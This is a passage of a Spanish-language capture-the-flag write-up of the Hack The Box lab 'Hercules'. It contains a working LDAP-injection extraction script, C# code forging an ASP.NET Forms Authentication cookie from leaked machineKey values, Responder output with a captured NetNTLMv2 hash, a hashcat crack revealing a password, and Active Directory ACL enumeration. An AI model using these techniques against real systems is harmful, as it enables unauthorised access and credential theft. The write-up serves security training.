urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

SUCCESS_INDICATOR = "Login attempt failed"

USUARIOS = [
    "adriana.i",
    "angelo.o",
    "ashley.b",
    "bob.w",
    "camilla.b",
    "clarissa.c",
    "elijah.m",
    "fiona.c",
    "harris.d",
    "heather.s",
    "jacob.b",
    "jennifer.a",
    "jessica.e",
    "joel.c",
    "johanna.f",
    "johnathan.j",
    "ken.w",
    "mark.s",
    "mikayla.a",
    "natalie.a",
    "nate.h",
    "patrick.s",
    "ramona.l",
    "ray.n",
    "rene.s",
    "shae.j",
    "stephanie.w",
    "stephen.m",
    "tanya.r",
    "tish.c",
    "vincent.g",
    "will.s",
    "zeke.s",
]

def get_token_and_cookie(session: requests.Session):
    '''
    Funcion para obtener el token anti-csrf y la cookie de sesion
    '''
    #<input name="__RequestVerificationToken" type="hidden" value="MjvBO7z2qyeZAbGfqX3h1pASNylz32RuFUXE83o01l04hLjMDsD1gl5xIHOMVYgjTzCqKxzH-bRU1HRiJPifc94Q2a52NYdjCetQPffh0Rs1" />
    response = session.get(url='https://hercules.htb/login', verify=False, timeout=5)

    filter = BeautifulSoup(response.text, "html.parser")
    tag = filter.find("input", {"name":"__RequestVerificationToken"})
    if tag and tag.has_attr("value"):
        return tag.get("value"), response.cookies.get("__RequestVerificationToken")
    return None, None


def test_ldap_description(usuario:str,description_prefix=""):
    '''
    Evaluar el atributo LDAP description
    '''
    session = requests.Session()
    token, cookie_session = get_token_and_cookie(session)
    cookie_session_format = {"__RequestVerificationToken":cookie_session}

    data_post = {
        "__RequestVerificationToken":token,
        "Username":quote(f"{usuario})(description={escape_filter_chars(description_prefix)}*"),
        "Password":"test",
        "RememberMe": "false"
    }

    try:
        response = session.post(url='https://hercules.htb/login', cookies=cookie_session_format, data=data_post, verify=False, timeout=5)
        return SUCCESS_INDICATOR in response.text
    except requests.exceptions.RequestException as e:
        print(f"Error en las peticionces web {e}")
    return False

def enumerate_description(usuario: str):
    '''
    Valida si los datos son correctos para el usuario solicitado y el atributo description
    '''
    if not test_ldap_description(usuario):
        print(f"[-] El usuario {usuario} no tiene un atributo description")
        return None
    
    print(f"[+] Buscando atributo description para el usuario {usuario}")
    description = ""
    while True:
        for letter in string.printable[:-5]:
            print(f"    [*] Extrayendo informacion de usuario {description}{letter}", end='\r')
            if test_ldap_description(usuario, description+letter):
                description+=letter
                break
        else:
            break

    if description:
        print(f"    [!] Completado para el usuario {usuario} --> {description}")
    else:
        print(f"    [-] No se ha encontrado un resultado valido para este usuario --> {usuario}")

def main():
    try:
        for usuario in USUARIOS:
            enumerate_description(usuario)
    except requests.exceptions.RequestException as e:
        print(f"Error en las peticiones web {e}")

if __name__ == '__main__':
    try:
        main()
    except KeyboardInterrupt as e:
        print("[+] Saliendo ...")
```

Entre los atributos examinados destacó department, cuyo contenido parecía reflejar categorías funcionales o roles organizativos asociados a los usuarios de la aplicación. Aunque la información recuperada no permitía establecer por sí sola una correspondencia inequívoca con los privilegios efectivos de las cuentas en Active Directory, aportaba elementos adicionales para comprender la clasificación de identidades y su posible relación con las funcionalidades expuestas por el entorno web.

<img src="assets/13.png">

La inspección de otros atributos reveló un hallazgo de mayor trascendencia desde la perspectiva de la seguridad de las credenciales. En particular, se identificó información con apariencia de contraseña almacenada en un campo descriptivo de un objeto del directorio. Esta circunstancia evidenciaba una potencial exposición de información sensible a través de atributos concebidos para almacenar contenido administrativo o descriptivo, cuya utilización como repositorios informales de secretos constituye una práctica incompatible con los principios de protección y segregación de credenciales.

<img src="assets/14.png">

Como parte de la preparación del entorno de análisis, se configuró el fichero /etc/krb5.conf para establecer los parámetros necesarios de interacción con la infraestructura Kerberos del dominio.

Esta adecuación permitió disponer de un contexto de autenticación coherente con la configuración identificada durante la enumeración inicial y facilitó la realización de comprobaciones posteriores mediante herramientas compatibles con los servicios de autenticación de Active Directory.

<img src="assets/15.png">

Seguidamente, se utilizó NetExec para contrastar la credencial recuperada frente al conjunto de identificadores previamente enumerados. La comprobación permitió establecer una correspondencia válida con la cuenta ken.w, confirmando que la información expuesta en el atributo descriptivo constituía una credencial funcional asociada a una identidad del dominio. 

<img src="assets/16.png">

Finalmente, se verificó la validez de las credenciales identificadas mediante una autenticación directa contra el formulario de acceso de la aplicación web. El resultado fue satisfactorio y permitió establecer una sesión autenticada bajo la identidad ken.w, materializando así el impacto práctico de la exposición de información sensible identificada durante la enumeración LDAP.

<img src="assets/17.png">

<p align="center"><strong><u>Privilege Escalation on Website</u></strong></p>

Una vez establecido el acceso autenticado a la aplicación web mediante las credenciales asociadas a la cuenta ken.w, se procedió a examinar las funcionalidades disponibles en el panel de administración, con el propósito de identificar recursos accesibles, restricciones de autorización y posibles vectores de ampliación de privilegios. La inspección inicial permitió reconocer diversas secciones destinadas a la gestión de formularios, la consulta de mensajes y la interacción con archivos alojados en el servidor.

Entre ellas destacó especialmente el apartado Forms, que incorporaba una funcionalidad de carga de archivos y constituía, por tanto, una superficie de interés para evaluar los controles de acceso y las restricciones aplicadas al tratamiento de contenido proporcionado por los usuarios.

<img src="assets/18.png">

Las comprobaciones efectuadas permitieron determinar que la identidad ken.w carecía de los permisos necesarios para utilizar dicha funcionalidad. Esta limitación evidenciaba la existencia de una diferenciación de capacidades dentro de la aplicación y motivó la evaluación de posibles mecanismos de elevación de privilegios en su propio contexto de autorización. Paralelamente, se identificó el apartado Downloads, desde el que era posible solicitar la recuperación de archivos almacenados en el servidor, circunstancia que justificó un análisis específico de los parámetros utilizados para seleccionar los recursos descargables.

<img src="assets/19.png">

Con objeto de examinar el comportamiento de esta funcionalidad, se interceptaron mediante Burp Suite las solicitudes HTTP generadas durante la descarga de archivos. El análisis permitió identificar el parámetro fileName, cuyo valor intervenía en la selección del recurso solicitado. La posibilidad de controlar dicho parámetro desde el cliente planteó la hipótesis de una eventual vulnerabilidad de lectura arbitraria de archivos, especialmente si la aplicación utilizaba directamente su contenido para construir rutas de acceso al sistema de archivos sin aplicar mecanismos adecuados de validación, normalización y restricción de directorios.

La caracterización tecnológica realizada durante las fases precedentes había permitido identificar una aplicación desarrollada sobre el ecosistema Microsoft ASP.NET. Considerando esta circunstancia, se orientaron las comprobaciones hacia la posible exposición del archivo Web.config, habitualmente utilizado para almacenar parámetros de configuración de aplicaciones ASP.NET. Las solicitudes efectuadas a través de la funcionalidad de descarga permitieron recuperar satisfactoriamente su contenido, confirmando la existencia de una debilidad de control de acceso a archivos que posibilitaba la divulgación de información interna de la aplicación.

El examen del archivo recuperado proporcionó información relevante sobre la arquitectura tecnológica del servicio, incluidas referencias al entorno de ejecución y a la utilización del patrón arquitectónico Model-View-Controller (MVC). Sin embargo, el hallazgo de mayor trascendencia fue la presencia de material criptográfico correspondiente a la configuración machineKey, junto con parámetros que evidenciaban la utilización de un mecanismo de autenticación basado en formularios, conocido como Forms Authentication.

<img src="assets/20.png">

En determinadas implementaciones de ASP.NET, la configuración machineKey proporciona las claves empleadas en operaciones de validación criptográfica y protección de datos asociados al funcionamiento de la aplicación. En el contexto analizado, su exposición adquiría especial relevancia debido a la utilización de la cookie .ASPXAUTH como mecanismo de persistencia del estado autenticado. 

<img src="assets/21.png">

La disponibilidad del material criptográfico comprometía las garantías de integridad y autenticidad de los tickets de autenticación protegidos mediante dichas claves, abriendo la posibilidad de manipular su contenido y generar representaciones criptográficamente válidas bajo las condiciones de configuración identificadas.

<img src="assets/28.png">

De forma complementaria, se profundizó en la enumeración de identidades y atributos del directorio aprovechando el acceso previamente obtenido mediante las credenciales de ken.w. Estas comprobaciones permitieron identificar la existencia del usuario web_admin, cuya denominación sugería una posible vinculación con funciones administrativas de la aplicación. 

<img src="assets/22.png">

Asimismo, la consulta del atributo LDAP department permitió recuperar el valor Web Administrator, aportando un indicio adicional sobre la existencia de una categoría funcional asociada a la administración del entorno web.

<img src="assets/23.png">

Aunque estos elementos no acreditaban por sí solos la pertenencia efectiva a un grupo privilegiado, proporcionaban referencias relevantes para interpretar la estructura de identidades y los posibles criterios de autorización utilizados por la aplicación.

La combinación de la información recuperada del directorio y la exposición de las claves criptográficas permitió orientar las siguientes comprobaciones hacia la integridad de los tickets de autenticación. Para ello, se recurrió a una utilidad desarrollada sobre .NET, diseñada para interpretar y descifrar tickets de Forms Authentication cuando se dispone del material criptográfico y de los parámetros de configuración correspondientes. 

```csharp

using System;
using AspNetCore.LegacyAuthCookieCompat;

namespace FormsEncryptor
{
    class Program
    {
        static void Main(string[] args)
        {
            string targetUser = "web_admin";
            string decryptionKey="B26C371EA0A71FA5C3C9AB53A343E9B962CD947CD3EB5861EDAE4CCC6B019581";
            string validationKey="EBF9076B4E3026BE6E3AD58FB72FF9FAD5F7134B42AC73822C5F3EE159F20214B73A80016F9DDB56BD194C268870845F7A60B39DEF96B553A022F1BA56A18B80";


            var ticket = new FormsAuthenticationTicket(1,
                   targetUser, //comment out if you want to change the username
                   DateTime.Now,
                   DateTime.Now.AddHours(24), // Add 120 minutes to expiry
                   false,
                   "web administrators",
                   "/");

            var legacyEncryptor = new  LegacyFormsAuthenticationTicketEncryptor(
                HexUtils.HexToBinary(decryptionKey),
                HexUtils.HexToBinary(validationKey),
                ShaVersion.Sha256
            );

            string encTicket = legacyEncryptor.Encrypt(ticket);
            Console.WriteLine(encTicket);
        }
    }
}
```

Posteriormente, se compiló el componente FormsDecrypt.cs y se utilizó para analizar el contenido criptográfico de la cookie .ASPXAUTH obtenida durante la sesión autenticada. La operación permitió recuperar satisfactoriamente la información protegida por el mecanismo de autenticación, corroborando que las claves expuestas eran compatibles con los parámetros empleados por la aplicación para proteger sus tickets.

<img src="assets/24.png">

Este resultado representó una constatación de especial relevancia: el material criptográfico recuperado no constituía únicamente información de configuración sensible, sino que permitía intervenir sobre el mecanismo utilizado por la aplicación para verificar la autenticidad de las sesiones. 

<img src="assets/25.png">

En consecuencia, la exposición de dichas claves comprometía la confianza depositada en los tickets de autenticación y posibilitaba evaluar la generación de credenciales de sesión modificadas que fueran aceptadas por el servidor.

<img src="assets/26.png">

A partir de la información obtenida, se confeccionó un ticket de autenticación modificado, asociado a un contexto de identidad con privilegios superiores dentro de la aplicación. La sustitución de la cookie .ASPXAUTH de la sesión original por el nuevo valor provocó que el servidor reconociera la sesión bajo un contexto de autorización correspondiente al rol Web Administrators.

<img src="assets/27.png">

<p align="center"><strong><u>Authentication as Natalie</u></strong></p>

Tras la obtención de un contexto de autenticación asociado al rol Web Administrators, se retomó el análisis de la funcionalidad de carga de archivos disponible en el apartado de gestión de formularios. A diferencia de las comprobaciones realizadas con la identidad inicialmente comprometida, las nuevas solicitudes generaban respuestas distintas, lo que evidenciaba una modificación en el tratamiento de las operaciones de carga como consecuencia del cambio de contexto de autorización.

La evaluación preliminar permitió identificar restricciones sobre los formatos de archivo admitidos por la aplicación. En particular, los intentos de incorporar recursos con extensiones .txt y .png fueron rechazados, comportamiento compatible con la existencia de una política de validación orientada a limitar la recepción de archivos a determinadas tipologías documentales.

Considerando que la funcionalidad estaba destinada a la presentación de informes, se planteó la posibilidad de que el sistema aceptase formatos ofimáticos convencionales. Esta hipótesis quedó corroborada mediante la utilización de un documento con extensión .docx, cuya carga fue admitida satisfactoriamente.

<img src="assets/29.png">

La aceptación de documentos ofimáticos introducía una superficie de análisis adicional, particularmente relevante por la posibilidad de que determinados formatos incorporasen referencias a recursos externos susceptibles de ser procesadas durante su apertura, inspección o tratamiento automatizado. En consecuencia, se preparó un documento de prueba con una referencia externa controlada, orientada a determinar si el procesamiento del archivo podía inducir comunicaciones salientes desde la infraestructura evaluada hacia un sistema bajo supervisión del equipo auditor.

<img src="assets/30.png">

Para observar las posibles interacciones de autenticación asociadas a dichas comunicaciones, se utilizó Responder, herramienta que permite registrar determinados intercambios de autenticación realizados mediante protocolos compatibles con NTLM. Tras incorporar el documento al apartado de presentación de informes, se constató una conexión entrante hacia el sistema de observación aproximadamente un minuto después de completarse la carga. La interacción permitió obtener material de autenticación correspondiente a un intercambio NTLM de desafío-respuesta, evidenciando que el tratamiento del documento había desencadenado una comunicación con implicaciones para la protección de las credenciales.

```text
┌──(usuario㉿kali)-[~/HTB/Hercules/content]
└─$ sudo responder -I tun0 -v
                                         __
  .----.-----.-----.-----.-----.-----.--|  |.-----.----.
  |   _|  -__|__ --|  _  |  _  |     |  _  ||  -__|   _|
  |__| |_____|_____|   __|_____|__|__|_____||_____|__|
                   |__|


[*] Tips jar:
    USDT -> 0xCc98c1D3b8cd9b717b5257827102940e4E17A19A
    BTC  -> bc1q9360jedhhmps5vpl3u05vyg4jryrl52dmazz49

[+] Poisoners:
    LLMNR                      [ON]
    NBT-NS                     [ON]
    MDNS                       [ON]
    DNS                        [ON]
    DHCP                       [OFF]
    DHCPv6                     [OFF]

[+] Servers:
    HTTP server                [ON]
    HTTPS server               [ON]
    WPAD proxy                 [OFF]
    Auth proxy                 [OFF]
    SMB server                 [ON]
    Kerberos server            [ON]
    SQL server                 [ON]
    FTP server                 [ON]
    IMAP server                [ON]
    POP3 server                [ON]
    SMTP server                [ON]
    DNS server                 [ON]
    LDAP server                [ON]
    MQTT server                [ON]
    RDP server                 [ON]
    DCE-RPC server             [ON]
    WinRM server               [ON]
    SNMP server                [ON]

[+] HTTP Options:
    Always serving EXE         [OFF]
    Serving EXE                [OFF]
    Serving HTML               [OFF]
    Upstream Proxy             [OFF]

[+] Poisoning Options:
    Analyze Mode               [OFF]
    Force WPAD auth            [OFF]
    Force Basic Auth           [OFF]
    Force LM downgrade         [OFF]
    Force ESS downgrade        [OFF]

[+] Generic Options:
    Responder NIC              [tun0]
    Responder IP               [10.10.1X.XX]
    Responder IPv6             [fe80::a0b1:c234:5678:d9e1]
    Challenge set              [random]
    Don't Respond To Names     ['ISATAP', 'ISATAP.LOCAL']
    Don't Respond To MDNS TLD  ['_DOSVC']
    TTL for poisoned response  [default]

[+] Current Session Variables:
    Responder Machine Name     [WIN-JPCXEPJYNGX]
    Responder Domain Name      [C22A.LOCAL]
    Responder DCE-RPC Port     [46541]

[*] Version: Responder 3.2.2.0
[*] Author: Laurent Gaffie, <lgaffie@secorizon.com>

[+] Listening for events...

[SMB] NTLMv2-SSP Client   : 10.129.242.196
[SMB] NTLMv2-SSP Username : HERCULES\natalie.a
[SMB] NTLMv2-SSP Hash     : natalie.a::HERCULES:76fd19141178352e:FD3C38CB7B182496A006E2E4DBEB1FB7:0101000000000000803984189495DD01C2A7CEB0FF27DBCE0000000002000800430032003200410001001E00570049004E002D004A00500043005800450050004A0059004E004700580004003400570049004E002D004A00500043005800450050004A0059004E00470058002E0043003200320041002E004C004F00430041004C000300140043003200320041002E004C004F00430041004C000500140043003200320041002E004C004F00430041004C0007000800803984189495DD0106000400020000000800300030000000000000000000000000200000D1FF2BE3561602FB070221BC694A2F1E861507EF3C6E1EBF6854AE1FE3949B010A001000000000000000000000000000000000000900200063006900660073002F00310030002E00310030002E00310034002E00330037000000000000000000
```

Este comportamiento resultaba especialmente significativo porque demostraba que la aceptación de archivos no constituía una operación necesariamente aislada del contexto de autenticación del sistema. La interacción observada ponía de manifiesto la posibilidad de que el procesamiento de contenido documental provocase solicitudes de autenticación hacia recursos externos, con la consiguiente exposición de información susceptible de ser utilizada en ataques posteriores contra las identidades involucradas.

Una vez recuperado el material de autenticación, se procedió a su análisis mediante Hashcat, con el propósito de evaluar la resistencia del secreto subyacente frente a procedimientos de recuperación de contraseñas sin conexión. Esta fase permitió trasladar la investigación desde la identificación de un comportamiento inseguro en el procesamiento documental hacia la valoración del riesgo asociado a la exposición de intercambios criptográficos de autenticación.

```text
┌──(usuario㉿kali)-[~/HTB/Hercules/content]
└─$  hashcat -a 0 hash /usr/share/wordlists/rockyou.txt
hashcat (v8.0.0) starting in autodetect mode

OpenCL API (OpenCL 3.0 PoCL 7.1+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 21.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
====================================================================================================================================================

OpenCL API (OpenCL 3.0 LINUX) - Platform #2 [Intel(R) Corporation]
==================================================================
* Device #02: Intel(R) Core(TM) i7-14700F, 4846/9757 MB (2439 MB allocatable), 4MCU

Hash-mode was not specified with -m. Attempting to auto-detect hash mode.
The following mode was auto-detected as the only one matching your input hash:

5600 | NetNTLMv2 | Network Protocol

NOTE: Auto-detect is best effort. The correct hash-mode is NOT guaranteed!
Do NOT report auto-detect issues unless you are certain of the hash type.

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256
Minimum salt length supported by kernel: 0
Maximum salt length supported by kernel: 256

Dictionary cache built:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344392
* Bytes.....: 139921507
* Speed.....: 4984 MiB/s
* Runtime...: 0.03s

Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 15 bits, 32768 entries, 0x00007fff mask, 131072 bytes
Rules: 1

Optimizers applied:
* Zero-Byte
* Not-Iterated
* Single-Hash
* Single-Salt

ATTENTION! Pure (unoptimized) backend kernels selected.
Pure kernels can crack longer passwords, but drastically reduce performance.
If you want to switch to optimized kernels, append -O to your commandline.
See the above message to find out about the exact limits.

Watchdog: Hardware monitoring interface not found on your system.
Watchdog: Temperature abort trigger disabled.

Host memory allocated for this attack: 514 MB (5539 MB free)

NATALIE.A::HERCULES:76fd19141178352e:fd3c38cb7b182496a006e2e4dbeb1fb7:0101000000000000803984189495dd01c2a7ceb0ff27dbce0000000002000800430032003200410001001e00570049004e002d004a00500043005800450050004a0059004e004700580004003400570049004e002d004a00500043005800450050004a0059004e00470058002e0043003200320041002e004c004f00430041004c000300140043003200320041002e004c004f00430041004c000500140043003200320041002e004c004f00430041004c0007000800803984189495dd0106000400020000000800300030000000000000000000000000200000d1ff2be3561602fb070221bc694a2f1e861507ef3c6e1ebf6854ae1fe3949b010a001000000000000000000000000000000000000900200063006900660073002f00310030002e00310030002e00310034002e00330037000000000000000000:Prettyprincess123!
                                                                                      
Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 5600 (NetNTLMv2)
Hash.Target......: NATALIE.A::HERCULES:76fd19141178352e:fd3c38cb7b1824...000000
Time.Started.....: Sat Dec 26 23:53:48 2026 (4 secs)
Time.Estimated...: Sat Dec 26 23:53:52 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: Feed (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#02........:  2638.9 kH/s (1.36ms) @ Accel:1024 Loops:1 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 10719232/14344392 (74.73%)
Rejected.........: 0/10719232 (0.00%)
Restore.Point....: 10715136/14344392 (74.70%)
Restore.Sub......: #02:0/0
Candidate.Engine.: Host Generator + PCIe
Candidates.#02...: Q11200329 -> Pre123

Started: Sat Dec 26 23:53:43 2026
Stopped: Sat Dec 26 23:53:52 2026
```

<p align="center"><strong><u>Shell as Auditor</u></strong></p>

Tras la obtención de credenciales válidas correspondientes a la identidad natalie.a, se procedió a ampliar el reconocimiento de la infraestructura interna con el propósito de determinar el alcance de los recursos accesibles mediante dicha cuenta, caracterizar sus permisos efectivos y localizar posibles relaciones de confianza o delegaciones administrativas susceptibles de adquirir relevancia durante las fases posteriores de la evaluación.

Las comprobaciones iniciales permitieron establecer que la infraestructura de dominio presentaba restricciones sobre la utilización de NTLM, circunstancia que condicionaba los mecanismos de autenticación disponibles para interactuar con los servicios corporativos. En consecuencia, las operaciones posteriores se orientaron hacia el empleo de Kerberos, utilizando las opciones de autenticación correspondientes en aquellas herramientas que ofrecían compatibilidad con dicho protocolo, como el modificador -k. 

La validación inicial de las credenciales se efectuó mediante NetExec, estableciendo una conexión autenticada contra el servicio Server Message Block (SMB). La respuesta obtenida confirmó la validez de la identidad utilizada y permitió enumerar los recursos compartidos accesibles, junto con los permisos asociados a cada uno de ellos. El análisis reveló que la mayoría de los recursos identificados únicamente concedían capacidades de lectura, mientras que el recurso denominado Reports presentaba adicionalmente permisos de escritura.

<img src="assets/31.png">

Esta particularidad adquiría relevancia desde la perspectiva de la seguridad, dado que la posibilidad de modificar contenido en un recurso compartido puede introducir superficies de interacción adicionales cuando los archivos almacenados son posteriormente consumidos por otros usuarios, servicios o procesos automatizados.

Con objeto de profundizar en la inspección de los recursos identificados, se preparó un contexto de autenticación Kerberos mediante kinit, obteniendo un ticket inicial de autenticación y almacenándolo en la caché de credenciales correspondiente. Esta operación permitió disponer de material de autenticación reutilizable por clientes compatibles con Kerberos, facilitando la exploración interactiva de los recursos SMB sin necesidad de proporcionar reiteradamente las credenciales de la cuenta.

<img src="assets/32.png">

La revisión sistemática de los recursos compartidos no permitió identificar inicialmente información de especial relevancia en la mayoría de las ubicaciones accesibles. Sin embargo, el recurso Department proporcionó una perspectiva significativa sobre la distribución funcional de la organización, al presentar una estructura de directorios articulada en torno a distintas áreas departamentales. Esta disposición resultaba coherente con la organización lógica previamente observada en Active Directory, aunque la correspondencia exacta entre las carpetas compartidas y las unidades organizativas del dominio requeriría una verificación adicional mediante la consulta de los objetos del directorio.

<img src="assets/33.png">

El examen individualizado de las ubicaciones departamentales reveló que la mayoría carecían de contenido. La excepción se encontraba en el directorio correspondiente al departamento de tecnologías de la información, identificado como IT, donde se localizaron dos archivos de interés: una comunicación de correo electrónico y un acceso directo de Windows. Ambos elementos fueron recuperados para su análisis, considerando su posible vinculación con procedimientos internos de administración y soporte técnico.

<img src="assets/34.png">

La inspección preliminar del archivo de acceso directo mediante la utilidad strings permitió identificar referencias a la ejecución de un script de PowerShell alojado en el directorio personal de la cuenta ashley.b. Esta observación sugería la existencia de un procedimiento administrativo centralizado o compartido, cuya ejecución dependía de un recurso ubicado en el espacio de archivos asociado a dicha identidad. 

<img src="assets/35.png">

El contenido de la comunicación de correo electrónico permitió contextualizar funcionalmente el acceso directo identificado. Según la información recuperada, el script estaba destinado a facilitar al equipo de soporte informático, denominado IT Support, la ejecución de operaciones de restablecimiento de contraseñas de usuarios. Este hallazgo adquiría especial relevancia debido a la naturaleza sensible de dichas operaciones, que requieren capacidades de administración sobre identidades y pueden encontrarse sujetas a mecanismos de delegación de permisos dentro de Active Directory.

La correlación entre ambos archivos permitió identificar una posible relación operativa entre la cuenta ashley.b, el equipo IT Support y un procedimiento de administración de credenciales. No obstante, la mera existencia del acceso directo y de la documentación asociada no acreditaba que la cuenta propietaria del script dispusiera de privilegios delegados, ni que su contenido pudiera ser modificado o ejecutado por cualquier usuario con acceso al recurso compartido.

En el contexto de la identidad natalie.a, las comprobaciones realizadas evidenciaron que el acceso al recurso Department se encontraba limitado a operaciones de lectura. Esta restricción impedía modificar directamente los archivos examinados mediante los permisos disponibles en dicho recurso, por lo que no se identificó en esta fase una vía inmediata de aprovechamiento basada en la alteración de su contenido.

Pese a ello, la información obtenida permitió incorporar a la investigación un nuevo elemento de interés: la existencia de un procedimiento de restablecimiento de contraseñas vinculado al equipo de soporte informático y referenciado desde un recurso compartido accesible a otras identidades del dominio. La identificación de este mecanismo proporcionaba una referencia concreta para posteriores comprobaciones sobre delegaciones administrativas, permisos de acceso a scripts y relaciones de autorización entre cuentas, especialmente si durante la investigación se obtuviera acceso a una identidad perteneciente al equipo responsable de dichas operaciones.

<img src="assets/36.png">

<p align="center"><strong><u>BloodHound Enumeration</u></strong></p>

Una vez obtenidas credenciales válidas correspondientes a la identidad de dominio natalie.a, se procedió a profundizar en el análisis de la estructura de autorización de Active Directory, con el propósito de identificar relaciones de pertenencia, delegaciones administrativas y posibles trayectorias de escalada de privilegios derivadas de configuraciones permisivas sobre los objetos del directorio. Para ello, se efectuó una recopilación de información mediante RustHound-ce, orientada a reconstruir las relaciones existentes entre usuarios, grupos, equipos y permisos de acceso, así como a determinar la posición relativa de la identidad comprometida dentro del modelo de seguridad del dominio.

<img src="assets/37.png">

Tras incorporar los datos recopilados a la plataforma de análisis, se identificó la cuenta natalie.a como una identidad bajo control del equipo auditor, permitiendo evaluar las relaciones de autorización alcanzables desde dicho contexto de seguridad. El examen inicial de sus pertenencias reveló su inclusión en el grupo Web Support, además de los grupos Domain Employees y Domain Users. Esta información permitió establecer una primera aproximación a las capacidades potencialmente heredadas por la cuenta mediante sus relaciones de pertenencia, especialmente aquellas derivadas de grupos funcionales con permisos delegados sobre determinados segmentos de la infraestructura.

<img src="assets/38.png">

El análisis de las relaciones de control asociadas al grupo Web Support permitió identificar la existencia de permisos GenericWrite sobre diversos objetos de usuario ubicados en la unidad organizativa Web Department. Este hallazgo adquiría especial relevancia desde la perspectiva de la seguridad de Active Directory, puesto que dicho derecho puede conferir capacidades de modificación sobre determinados atributos de los objetos afectados, dependiendo de la configuración efectiva de sus descriptores de seguridad y de las restricciones aplicables.

La presencia de estas delegaciones evidenciaba que las capacidades asociadas al grupo Web Support trascendían la mera pertenencia organizativa y alcanzaban operaciones de modificación sobre identidades del directorio. En consecuencia, la relación identificada constituía una posible superficie de escalada de privilegios mediante el aprovechamiento de permisos de escritura delegados, cuya viabilidad requería examinar los atributos modificables y las relaciones de autorización de cada objeto afectado.

Entre las identidades comprendidas en este ámbito de control destacó especialmente bob.w, cuya pertenencia al grupo Recruitment Managers introducía una relación adicional de interés. La concurrencia de permisos de modificación sobre dicha cuenta y su vinculación con un grupo funcional diferenciado justificaba profundizar en el análisis de sus privilegios efectivos, así como en las posibles relaciones de autorización que pudieran derivarse de su contexto de pertenencia.

<img src="assets/39.png">

Antes de emprender una revisión individualizada de las listas de control de acceso (Access Control Lists, ACL) y de las entradas de control de acceso (Access Control Entries, ACE) asociadas a los objetos identificados, se amplió el análisis mediante las capacidades de representación de trayectorias de BloodHound. El objetivo consistía en localizar posibles relaciones de control que condujeran hacia identidades o sistemas con capacidades de administración remota, priorizando aquellas rutas cuya materialización pudiera proporcionar un contexto de acceso más privilegiado dentro de la infraestructura.

En este contexto, se examinó especialmente la presencia de relaciones CanPSRemote, utilizadas por BloodHound para representar determinadas capacidades de establecimiento de sesiones remotas mediante PowerShell. Estas relaciones resultaban pertinentes debido a la exposición previamente identificada del servicio Windows Remote Management (WinRM), aunque su presencia en el grafo no constituía, por sí misma, una garantía de conectividad ni de autorización efectiva sobre el servicio.

La exploración de las trayectorias disponibles permitió identificar dos identidades de especial interés, auditor y ashley.b, vinculadas a relaciones de autorización que involucraban grupos funcionales de soporte técnico, identificados bajo denominaciones asociadas a Helpdesk. Sin embargo, las rutas representadas dependían de pertenencias o relaciones de control que todavía no se encontraban al alcance de la identidad comprometida, por lo que no constituían vías inmediatamente materializables de acceso remoto.

La identificación de ashley.b resultó particularmente significativa por su correspondencia con una identidad previamente localizada durante la inspección del recurso compartido Department, donde se había identificado un acceso directo que referenciaba un script de PowerShell alojado en su directorio personal y vinculado documentalmente con operaciones de restablecimiento de contraseñas. Esta convergencia de evidencias permitió establecer una relación de interés entre la estructura de permisos del dominio y los procedimientos administrativos internos descubiertos durante la enumeración de recursos compartidos.

<img src="assets/40.png">

<p align="center"><strong><u>Enumerate ACLs</u></strong></p>

Con el propósito de profundizar en las relaciones de autorización identificadas durante el análisis mediante BloodHound, se procedió a realizar una inspección individualizada de los descriptores de seguridad asociados a determinados objetos de Active Directory. Aunque la representación gráfica proporcionada por dicha plataforma había permitido reconocer posibles trayectorias de control entre identidades y grupos, resultaba necesario examinar con mayor granularidad las entradas de control de acceso responsables de dichas relaciones, especialmente aquellas derivadas de mecanismos de delegación administrativa e inherencia de permisos dentro de la jerarquía del directorio.

<img src="assets/41.png">

Para ello, se recurrió a PowerView, utilizando las credenciales correspondientes a la identidad natalie.a para establecer un contexto de consulta autenticado. Esta herramienta permitió acceder a información detallada sobre las listas de control de acceso discrecional (Discretionary Access Control Lists, DACL) asociadas a los objetos del dominio, facilitando la identificación de los principales de seguridad autorizados, los derechos concedidos y las condiciones de aplicación de cada entrada.

El análisis inicial se centró en la cuenta auditor, previamente identificada como una identidad de interés durante la exploración de las relaciones de autorización del dominio. Mediante la función Get-ObjectAcl se recuperaron las entradas de control de acceso asociadas a su objeto de directorio, permitiendo examinar los permisos asignados a los distintos principales de seguridad. Entre las relaciones identificadas destacó la presencia del grupo HERCULES\Recruitment Managers, cuya intervención en el modelo de autorización de una identidad perteneciente al departamento de seguridad justificaba una investigación específica sobre el alcance de sus capacidades delegadas.

<img src="assets/42.png">

Con objeto de aislar las autorizaciones correspondientes a dicho grupo, se filtraron los resultados de la enumeración para examinar exclusivamente las entradas vinculadas a Recruitment Managers. Esta operación permitió identificar una entrada de control de acceso de tipo ACCESS_ALLOWED_OBJECT_ACE en el descriptor de seguridad del objeto CN=Auditor,OU=Security Department,OU=DCHERCULES,DC=hercules,DC=htb, mediante la cual se concedía el derecho WriteProperty al grupo analizado.

La naturaleza de esta entrada resultaba especialmente relevante, puesto que el derecho WriteProperty no implica necesariamente una capacidad indiscriminada de modificación sobre todos los atributos del objeto. En las entradas de control de acceso específicas de objeto, su alcance puede encontrarse delimitado mediante identificadores globalmente únicos (Globally Unique Identifiers, GUID), que permiten restringir la autorización a determinados atributos o conjuntos de propiedades del esquema de Active Directory.

El examen de los identificadores asociados al campo ObjectAceType permitió relacionar las autorizaciones observadas con los atributos WriteRDN y Common-Name, vinculados a la modificación de componentes de la denominación relativa de los objetos del directorio. Esta circunstancia sugería que el grupo Recruitment Managers disponía de capacidades de modificación sobre determinados elementos de identificación nominal de la cuenta auditor, cuya relevancia debía interpretarse conjuntamente con los permisos establecidos sobre su contenedor organizativo.

